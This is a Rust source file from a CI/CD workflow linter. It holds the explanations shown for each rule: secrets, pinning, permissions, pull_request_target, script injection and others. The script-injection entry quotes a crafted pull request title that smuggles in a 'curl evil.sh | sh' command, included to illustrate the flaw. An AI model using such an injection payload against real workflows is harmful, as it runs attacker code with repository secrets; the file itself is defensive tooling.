//! What each rule means, in a few sentences: the text behind `--explain` and the findings browser's `x`.

use crate::rule_codes;

/// One rule's explanation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Explanation {
    pub code: &'static str,
    pub title: &'static str,
    pub detail: &'static str,
}

const TABLE: &[(&str, &str, &str)] = &[
        (
            rule_codes::EMPTY_PIPELINE,
            "Pipeline has no jobs defined",
            "Every CI/CD pipeline must define at least one job. An empty pipeline \
             will fail immediately when triggered. Add a 'jobs:' block with at \
             least one job entry. Not reported when the jobs can come from \
             elsewhere: a GitLab CI file with an 'include:', or a CircleCI config \
             whose workflows run only jobs of orbs and approvals.",
        ),
        (
            rule_codes::DUPLICATE_JOB_ID,
            "Duplicate job ID",
            "Each job in a pipeline must have a unique identifier. Duplicate IDs \
             cause ambiguous dependency references and will be rejected by most CI \
             providers. Rename one of the duplicate jobs.",
        ),
        (
            rule_codes::EMPTY_JOB_STEPS,
            "Job has no steps",
            "A job with no steps does no work. This is usually a mistake — either \
             you forgot to add steps, or you should remove the job entirely. In a \
             GitLab CI file with an 'include:' it is reported as Info, because the \
             script can be in the included file.",
        ),
        (
            rule_codes::MISSING_DEPENDENCY,
            "Job depends on non-existent job",
            "A job listed in 'needs:' does not exist. This will cause the pipeline \
             to fail at startup. Either add the missing job or remove the dependency.",
        ),
        (
            rule_codes::CIRCULAR_DEPENDENCY,
            "Circular dependency detected",
            "Two or more jobs form a dependency cycle (A needs B, B needs A). \
             The pipeline can never start because each job is waiting for another. \
             Remove one of the edges in the cycle to break it.",
        ),
        (
            rule_codes::HARDCODED_SECRET,
            "Hardcoded secret in env var",
            "An environment variable name or value looks like it contains a secret \
             (API key, token, password). Hardcoded secrets are committed to version \
             control and are a serious security risk. Use '${{ secrets.YOUR_SECRET }}' \
             instead and store the value in your repository's secret settings. \
             Detection uses a small neural network and a tree forest embedded in pipechecker \
             (a multilayer perceptron and gradient-boosted trees over character patterns of \
             the value, trained offline; their scores are averaged) together with \
             exact rules that skip references, numbers, versions and hashes. A value that raises nothing as written is also unwrapped and decoded (quotes, bearer and \
             token prefixes, percent, base64, hex, URL, connection string, JSON; three layers) and judged \
             again. It also checks \
             action inputs (with:). The score is shown in the message. Turn it off with \
             'ml_secret_detection: false' in .pipecheckerrc.yml to use the original heuristic. \
             See docs/ML_SECRET_DETECTOR.md.",
        ),
        (
            rule_codes::SECRET_REFERENCE,
            "Secret reference in run block",
            "Informational: a step references a secret via '${{ secrets.X }}'. \
             Ensure the secret is configured in your repository or organisation settings. \
             Off by default because it is noise on most projects; turn it on with \
             'PC007: info' under 'rules:' in .pipecheckerrc.yml.",
        ),
        (
            rule_codes::UNDECLARED_ENV_VAR,
            "Undeclared environment variable referenced",
            "A step references '${{ env.X }}' but X is not declared in any 'env:' \
             block at the pipeline, job, or step level. This will expand to an empty \
             string at runtime, which is almost never intentional. Declare the variable \
             in an appropriate 'env:' block.",
        ),
        (
            rule_codes::UNPINNED_ACTION,
            "Unpinned GitHub Action",
            "An action is referenced without a version tag (e.g. 'uses: actions/checkout'). \
             Without a pin, the action can change silently on the next run, breaking \
             your pipeline or introducing security issues. Add '@v4' (or a specific SHA) \
             to pin the version. CircleCI steps are not checked: they have no version, \
             and that of an orb is written under 'orbs:'.",
        ),
        (
            rule_codes::DOCKER_LATEST_TAG,
            "Docker image uses :latest tag",
            "Using ':latest' makes builds non-reproducible — the image can change on \
             any push. Pin to a specific version tag (e.g. 'node:24-alpine') to ensure \
             consistent behaviour. Run 'pipechecker --fix' to apply known pinned versions \
             automatically. An image without a tag is reported too, because it means \
             ':latest'. It is not when the last part of its name has a variable (GitLab CI, \
             CircleCI) or a '${{ }}' (GitHub Actions), because the value can hold the tag. \
             '$CI_REGISTRY_IMAGE' alone never holds one, so that is reported.",
        ),
        (
            rule_codes::MISSING_TIMEOUT,
            "Job has no timeout",
            "A job without a timeout can run indefinitely if it hangs, wasting CI \
             minutes and blocking other runs. Add 'timeout-minutes: 30' (GitHub \
             Actions) or 'timeout: 30m' (GitLab CI) to the job. Reported as Info; use \
             'PC011: warning' under 'rules:' in .pipecheckerrc.yml to make it count \
             with --strict or --ci. CircleCI has no job-level timeout setting, so it \
             is not checked there.",
        ),
        (
            rule_codes::MISSING_TRIGGER,
            "Workflow missing 'on' trigger",
            "A GitHub Actions workflow without an 'on:' block will never be triggered \
             automatically. Add at least one trigger such as 'on: push' or \
             'on: [push, pull_request]'.",
        ),
        (
            rule_codes::MISSING_RUNS_ON,
            "Job missing 'runs-on'",
            "GitHub Actions requires every job to specify where it runs via 'runs-on:' \
             (e.g. 'runs-on: ubuntu-latest'). Without this field the workflow is invalid.",
        ),
        (
            rule_codes::MISSING_PERMISSIONS,
            "Missing permissions declaration",
            "A GitHub Actions job without an explicit 'permissions:' block inherits \
             the repository-level GITHUB_TOKEN permissions, which may be 'write-all' \
             by default. This violates the principle of least privilege and can allow \
             a compromised action to write to your repository. Add a 'permissions:' \
             block to each job (or at the top level) to restrict access. The suggestion \
             names the scopes the job's actions and commands need at least (from a lookup \
             table of what well-known actions require); it is a starting point, not a \
             promise that the job will pass. \
             See: https://docs.github.com/en/actions/security-guides/automatic-token-authentication",
        ),
        (
            rule_codes::INVALID_YAML,
            "Invalid YAML syntax",
            "The file is not valid YAML. Fix syntax errors (unclosed brackets, bad \
             indentation, reserved characters) before running other checks. \
             Tools like 'yamllint' can help locate the exact problem.",
        ),
        (
            rule_codes::CONCURRENCY_CANCEL_MISSING,
            "Concurrency group does not set 'cancel-in-progress'",
            "Without 'cancel-in-progress', a new run in the group waits until the run in \
             progress ends. Say which one you want: 'true' stops the outdated run, which saves \
             CI minutes for tests and checks; 'false' lets it finish, which is right for a \
             deploy or a release. A written 'true', 'false' or expression is not reported, and \
             neither is 'queue: max', which GitHub does not accept together with 'true'. \
             Reported as Info.",
        ),
        (
            rule_codes::CACHE_STATIC_KEY,
            "Cache action uses static key without 'hashFiles'",
            "Using actions/cache with a static string key means the cache is never \
             automatically invalidated when your dependencies change. Include \
             '${{ hashFiles(...) }}' in the key to ensure fresh caches. A key is not \
             reported either when an expression in it reads the output of a step or a job, \
             github.run_id or github.run_number, or a name whose last part, after a dot, '_' or \
             '-', is a word for a hash (github.sha, env.TOOL_SHA256).",
        ),
        (
            rule_codes::ARTIFACT_NO_RETENTION,
            "Upload-artifact missing 'retention-days'",
            "The actions/upload-artifact action retains artifacts for 90 days by default. \
             This quickly consumes repository storage quotas. Add 'retention-days: 7' \
             (or another low number) to save space.",
        ),
        (
            rule_codes::DEPRECATED_ACTION,
            "Deprecated GitHub Actions feature",
            "This workflow uses a deprecated GitHub Actions feature. 'set-output' and \
             'save-state' commands are deprecated — use '$GITHUB_OUTPUT' and \
             '$GITHUB_STATE' environment files instead. Node.js 20 and older are \
             end-of-life — upgrade to node:22 or later. Old action versions (@v1, @v2) \
             may have security vulnerabilities. Version 3 of actions/upload-artifact and \
             actions/download-artifact is shut down on github.com: a run that uses it fails. \
             Enterprise Server is not affected.",
        ),
        (
            rule_codes::EXCESSIVE_TIMEOUT,
            "Excessive job timeout",
            "This job has a timeout exceeding 60 minutes. Excessive timeouts waste CI \
             minutes and may indicate a configuration problem. Consider reducing the \
             timeout or splitting the job into smaller units.",
        ),
        (
            rule_codes::MISSING_CONCURRENCY,
            "Missing concurrency group",
            "This workflow has no 'concurrency:' group. Without concurrency control, \
             multiple runs of the same workflow can execute simultaneously, wasting CI \
             minutes. Add a concurrency group with 'cancel-in-progress: true' to \
             automatically cancel outdated runs, or with 'false' if a run must finish, such as a \
             deploy. A workflow that others only call (workflow_call is its one trigger) is not \
             reported: the group belongs in the workflow that calls it.",
        ),
        (
            rule_codes::LARGE_MATRIX_NO_FAILFAST,
            "Large matrix without fail-fast",
            "This matrix strategy has more than 9 combinations without 'fail-fast: false'. \
             A failing job in a large matrix will cancel all other jobs, potentially hiding \
             useful test results. Consider adding 'fail-fast: false' for large matrices.",
        ),
        (
            rule_codes::PR_TARGET_INSECURE,
            "Insecure pull_request_target usage",
            "This workflow uses 'pull_request_target' and checks out the pull request's own \
             code (its head commit or branch, its merge commit or its fork). \
             pull_request_target runs with the base repository's secrets and a token that can \
             write, so a pull request from a fork could run its own code with them. Build and \
             test pull request code with the 'pull_request' trigger instead. A checkout with \
             no 'ref:' gets the base branch and is not flagged. A pull_request_target workflow \
             with no checkout at all gets a general reminder to keep secrets away from \
             untrusted code.",
        ),
        (
            rule_codes::TIMEOUT_TOO_LOOSE,
            "Timeout far longer than observed run times",
            "Opt-in (needs --run-history). The job's timeout-minutes is at least 10x longer than \
             how long this workflow actually runs, so a hung run would waste up to that many runner \
             minutes before stopping. The reference is the 95th-percentile run time for a single \
             unconditional job, and the longest observed run otherwise (a job that runs only on some \
             triggers would look short). Nothing is flagged if any run, cancelled ones included, lasted \
             at least half the timeout. A data-driven check derived from run-history analysis, not a \
             learned model. Produce the history with: gh api -X GET repos/OWNER/REPO/actions/workflows/FILE/runs \
             -f status=completed -f per_page=100 --jq '[.workflow_runs[] | {conclusion, event, \
             attempt: .run_attempt, duration_seconds: ((.updated_at|fromdate) - (.run_started_at|fromdate))}]'",
        ),
        (
            rule_codes::UNKNOWN_KEY,
            "Unknown key",
            "The file has a top-level key this CI system does not define. It is usually a typo \
             (for example 'job:' instead of 'jobs:') or a setting that was moved. Check the \
             spelling against the provider's documentation. Keys that start with '.' are treated as \
             hidden templates and are not reported. In GitHub Actions the keys of jobs and steps are \
             checked too, but only a key that is one letter away from a real one is reported, such as \
             'timeout-minute:'. That is a warning, because GitHub refuses to run such a file.",
        ),
        (
            rule_codes::MISSING_KEY,
            "A key this CI system expects is missing",
            "A setting that the provider requires or recommends is absent: 'stages' in GitLab CI, \
             'version' in CircleCI, or an executor for a CircleCI job. Add it, or silence this \
             rule with `PC027: off` in .pipecheckerrc.yml if you rely on the provider's default.",
        ),
        (
            rule_codes::GITLAB_INCLUDE,
            "GitLab include needs a look",
            "A GitLab 'include:' entry points at a local file that does not exist or lies outside the \
             project, or at something PipeChecker cannot look up from here: a remote or project \
             file, or a local path with a wildcard or a variable. The jobs inside it were not \
             checked. For local includes fix the path; for remote ones make sure the address works \
             in your runner and consider 'allow_failure' for resilience.",
        ),
        (
            rule_codes::SCRIPT_INJECTION,
            "Script injection",
            "A '${{ ... }}' expression that an outsider controls (a pull request or issue title or \
             body, a branch name, a commit message, a comment) is written straight into a 'run:' \
             script or a github-script 'script:'. The value is pasted into the script text before \
             it runs, so a crafted title like \"; curl evil.sh | sh; \" runs commands with the \
             workflow's permissions and secrets. Pass the value through an environment variable \
             ('env: TITLE: ${{ ... }}' and use \"$TITLE\" in the script), which the shell reads as \
             data. Branch and tag names, workflow_dispatch inputs and repository_dispatch payloads \
             are reported at Info level, since setting them needs push or write access. Exact rule; \
             turn it off with `PC029: off` in .pipecheckerrc.yml.",
        ),
        (
            rule_codes::CHECKOUT_CREDENTIALS,
            "Checkout keeps credentials",
            "A job checks out the repository with 'actions/checkout' and does not set \
             'persist-credentials: false', so the job's GITHUB_TOKEN stays available to every later \
             step and action in the job, including third-party actions. A job that only builds or \
             tests does not need it. Add 'with: persist-credentials: false' to the checkout. The rule \
             skips jobs that push, commit, tag, open a pull request or release, fetch, pull or update submodules from the remote (a private repository needs the token), that give the checkout \
             its own token or ssh-key, or that have 'contents: write' permission. About a third of \
             public workflows would be flagged and the rule was not gated on a precision review, so \
             it is off by default; turn it on with 'PC030: info' under 'rules:' in .pipecheckerrc.yml.",
        ),
        (
            rule_codes::MOVING_ACTION_REF,
            "Action follows a branch",
            "A step or a reusable-workflow call is pinned to a branch name such as '@main', '@master', \
             '@develop', '@latest' or '@stable'. A branch moves: whoever can push to it changes the code \
             your job runs, and that code runs with the job's token and secrets. Pin it to a release \
             tag, or better to a full 40-character commit SHA with the tag in a comment \
             ('uses: owner/tool@<commit> # v1.2.3'). Local actions ('./path' or '$/path'), 'docker://' images and \
             refs written as expressions are not checked. It is an Info finding, so a strict run does \
             not fail on it; raise it with 'PC031: warning' under 'rules:' in .pipecheckerrc.yml, or \
             turn it off with 'PC031: off'.",
        ),
        (
            rule_codes::ACTION_NOT_SHA,
            "Action not pinned to a full commit",
            "A step or a reusable-workflow call is not pinned to a full 40-character commit SHA. It uses \
             a tag ('@v4', '@v1.2.3'), a short commit ('@a1b2c3d') or a branch that PC031 does not name \
             ('@release/v1'). The owner of the action can move a tag or a branch to different code, and the \
             job's token and secrets go to whatever the ref points at later. Only the full commit SHA cannot \
             change. Pin the full commit SHA and keep the tag in a comment ('uses: owner/tool@<commit> # v4'). \
             In a sample of about 3,300 workflows of popular repositories, about a third used a tag \
             somewhere, so the rule is off by default; turn it on with 'PC032: info' under 'rules:' in \
             .pipecheckerrc.yml. An action on a branch that PC031 names, such as '@main', is reported as \
             PC031 instead, never as both.",
        ),
        (
            rule_codes::UNKNOWN_NAME,
            "Expression reads a name that does not exist",
            "An expression reads 'steps.<id>', 'needs.<job>' or 'inputs.<name>', and there is no such \
             name: no step in the job has that id, this job does not need that job (directly, or through a \
             job it needs), or no trigger declares that input. GitHub does not report it. It puts an \
             empty value there, so the step runs with a missing tag, path or flag, or a condition \
             gives the wrong answer. Correct the spelling, add the 'id:', add the job to 'needs:', or declare the \
             input. Upper and lower case do not matter. Names chosen while the workflow runs \
             ('steps[matrix.id]') and 'matrix.<name>' are not checked. Turn the rule off with 'PC033: off' under 'rules:' in .pipecheckerrc.yml.",
        ),
        (
            rule_codes::ALWAYS_TRUE_CONDITION,
            "Condition is always true",
            "An 'if:' has text outside its '${{ }}', such as 'if: ${{ a }} || ${{ b }}'. GitHub fills \
             in each '${{ }}' and gets a text, here 'false || false'. A text that is not empty counts \
             as true, so the condition stops nothing. Put the whole condition inside one pair of \
             braces ('if: ${{ a || b }}') or leave the braces out ('if: a || b'). Turn the rule off \
             with 'PC034: off' under 'rules:' in .pipecheckerrc.yml.",
        ),
];

/// The explanation for a rule code (any letter case), or `None` for a code that does not exist.
pub fn rule(code: &str) -> Option<Explanation> {
    let upper = code.to_uppercase();
    TABLE
        .iter()
        .find(|(c, _, _)| *c == upper)
        .map(|&(code, title, detail)| Explanation {
            code,
            title,
            detail,
        })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_rule_code_has_an_explanation() {
        for code in rule_codes::ALL {
            let e = rule(code).unwrap_or_else(|| panic!("{code} has no explanation"));
            assert_eq!(e.code, *code);
            assert!(!e.title.is_empty() && e.detail.len() > 40, "{code}");
        }
        assert_eq!(
            TABLE.len(),
            rule_codes::ALL.len(),
            "a rule is listed twice or is not a rule"
        );
    }

    #[test]
    fn the_letter_case_does_not_matter_and_an_unknown_code_is_none() {
        assert_eq!(rule("pc006"), rule("PC006"));
        assert!(rule("PC024").is_none(), "PC024 is retired");
        assert!(rule("nope").is_none());
    }
}
